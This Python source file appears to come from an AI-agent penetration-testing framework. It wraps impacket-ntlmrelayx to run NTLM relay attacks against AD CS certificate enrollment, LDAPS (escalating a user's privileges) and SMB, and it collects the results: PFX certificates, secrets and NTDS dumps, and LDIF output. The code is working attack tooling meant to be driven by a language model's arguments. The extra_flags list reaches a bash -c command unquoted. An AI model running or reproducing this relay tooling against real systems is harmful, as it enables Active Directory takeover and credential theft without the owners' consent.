"""RelayListener — start/poll/stop impacket-ntlmrelayx inside the sandbox.

Mirrors the ReverseListener pattern: a backgrounded daemon whose stdout
is captured into a log file under /tmp/hellhound/relay/<id>.log, with
poll() reading the delta since last read. Output artifacts (PFX, secrets
dumps, ldif) land in /tmp/hellhound/relay/<id>-out/ via ntlmrelayx's
own --output-file / cert save semantics.

The listener self-registers in sandbox._relay_listeners on start() and
removes itself on stop(); Sandbox.stop() also iterates the dict as a
safety net (same pattern as ReverseListener).
"""
import contextlib
import shlex
from dataclasses import dataclass, field
from typing import TYPE_CHECKING, Literal

if TYPE_CHECKING:
    from hellhound.sandbox import Sandbox

RelayMode = Literal["adcs_http", "ldaps", "smb"]

_RELAY_DIR = "/tmp/hellhound/relay"


@dataclass
class RelayListener:
    listener_id: str
    mode: RelayMode
    relay_target: str
    listener_ip: str
    log_path: str
    output_dir: str
    pid_path: str
    sandbox: "Sandbox"
    _read_offset: int = field(default=0, repr=False)
    _stopped: bool = field(default=False, repr=False)

    @classmethod
    def start(
        cls,
        *,
        sandbox: "Sandbox",
        listener_id: str,
        mode: RelayMode,
        relay_target: str,
        listener_ip: str,
        template: str = "DomainController",
        extra_flags: list[str] | None = None,
    ) -> "RelayListener":
        log_path = f"{_RELAY_DIR}/{listener_id}.log"
        output_dir = f"{_RELAY_DIR}/{listener_id}-out"
        pid_path = f"{_RELAY_DIR}/{listener_id}.pid"

        flags = cls._build_flags(
            mode=mode,
            relay_target=relay_target,
            listener_ip=listener_ip,
            template=template,
            log_path=log_path,
            extra_flags=extra_flags,
        )
        # Wrap ntlmrelayx in `bash -c "<cmd> & echo $! > pid"` so PID is
        # the ntlmrelayx process itself, not the shell wrapper.
        spawn_cmd = (
            f"mkdir -p {output_dir} {_RELAY_DIR}; "
            f": > {log_path}; "
            f'nohup bash -c "impacket-ntlmrelayx {flags} & echo $! > {pid_path}; wait" '
            f">/dev/null 2>&1 &"
        )
        result = sandbox.execute(spawn_cmd)
        if result.exit_code != 0:
            raise RuntimeError(
                f"failed to start relay listener {listener_id}: "
                f"exit={result.exit_code} stdout={result.stdout[:200]}"
            )

        listener = cls(
            listener_id=listener_id,
            mode=mode,
            relay_target=relay_target,
            listener_ip=listener_ip,
            log_path=log_path,
            output_dir=output_dir,
            pid_path=pid_path,
            sandbox=sandbox,
        )
        sandbox._relay_listeners[listener_id] = listener
        return listener

    @staticmethod
    def _build_flags(
        *,
        mode: RelayMode,
        relay_target: str,
        listener_ip: str,
        template: str,
        log_path: str,
        extra_flags: list[str] | None,
    ) -> str:
        # relay_target / template / log_path are LLM-controllable or
        # derived from LLM-controllable args (listener_id flows into
        # log_path). They land inside a `bash -c "..."` wrapper, so we
        # shlex.quote them to prevent breakout via shell metacharacters.
        # listener_ip is IP-validated upstream by the engine-step.
        common = (
            f"-t {shlex.quote(relay_target)} "
            f"--interface-ip {listener_ip} "
            f"--output-file {shlex.quote(log_path)} "
            f"--no-multirelay "
            f"-smb2support"
        )
        if mode == "adcs_http":
            mode_flags = f"--adcs --template {shlex.quote(template)}"
        elif mode == "ldaps":
            mode_flags = "--escalate-user temp --no-da"
        elif mode == "smb":
            mode_flags = ""
        else:
            raise ValueError(f"unknown relay mode: {mode}")
        suffix = " ".join(extra_flags) if extra_flags else ""
        return f"{common} {mode_flags} {suffix}".strip()

    def poll(self) -> str:
        """Return new log content written since the last poll() call."""
        result = self.sandbox.execute(f"cat {self.log_path} 2>/dev/null || true")
        full = result.stdout or ""
        new = full[self._read_offset:]
        self._read_offset = len(full)
        return new

    def artifacts(self) -> dict[str, str]:
        """Scan output_dir for known artifact types.

        Returns a dict keyed by artifact kind ('pfx', 'cert_b64',
        'secrets', 'ldif'). Empty dict if nothing landed.
        """
        result = self.sandbox.execute(f"ls -1 {self.output_dir} 2>/dev/null || true")
        files = [ln.strip() for ln in (result.stdout or "").splitlines() if ln.strip()]
        out: dict[str, str] = {}
        for f in files:
            full = f"{self.output_dir}/{f}"
            lf = f.lower()
            if lf.endswith(".pfx"):
                out["pfx"] = full
            elif lf.endswith(".b64"):
                out["cert_b64"] = full
            elif "secrets" in lf or "ntds" in lf:  # noqa: SIM114
                out["secrets"] = full
            elif lf.endswith(".sam") and "secrets" not in out:
                out["secrets"] = full
            elif lf.endswith(".ldif"):
                out["ldif"] = full
        return out

    def stop(self) -> None:
        if self._stopped:
            return
        # TERM then KILL on the PID written by `echo $!`. Idempotent —
        # swallow non-zero exit (already dead, etc.).
        kill_cmd = (
            f"if [ -f {self.pid_path} ]; then "
            f"  PID=$(cat {self.pid_path}); "
            f"  kill -TERM \"$PID\" 2>/dev/null; "
            f"  sleep 1; "
            f"  kill -KILL \"$PID\" 2>/dev/null; "
            f"  rm -f {self.pid_path}; "
            f"fi"
        )
        # Cleanup path must never raise — already-dead PIDs or missing
        # binaries shouldn't surface to the caller.
        with contextlib.suppress(Exception):
            self.sandbox.execute(kill_cmd)
        self._stopped = True
        self.sandbox._relay_listeners.pop(self.listener_id, None)
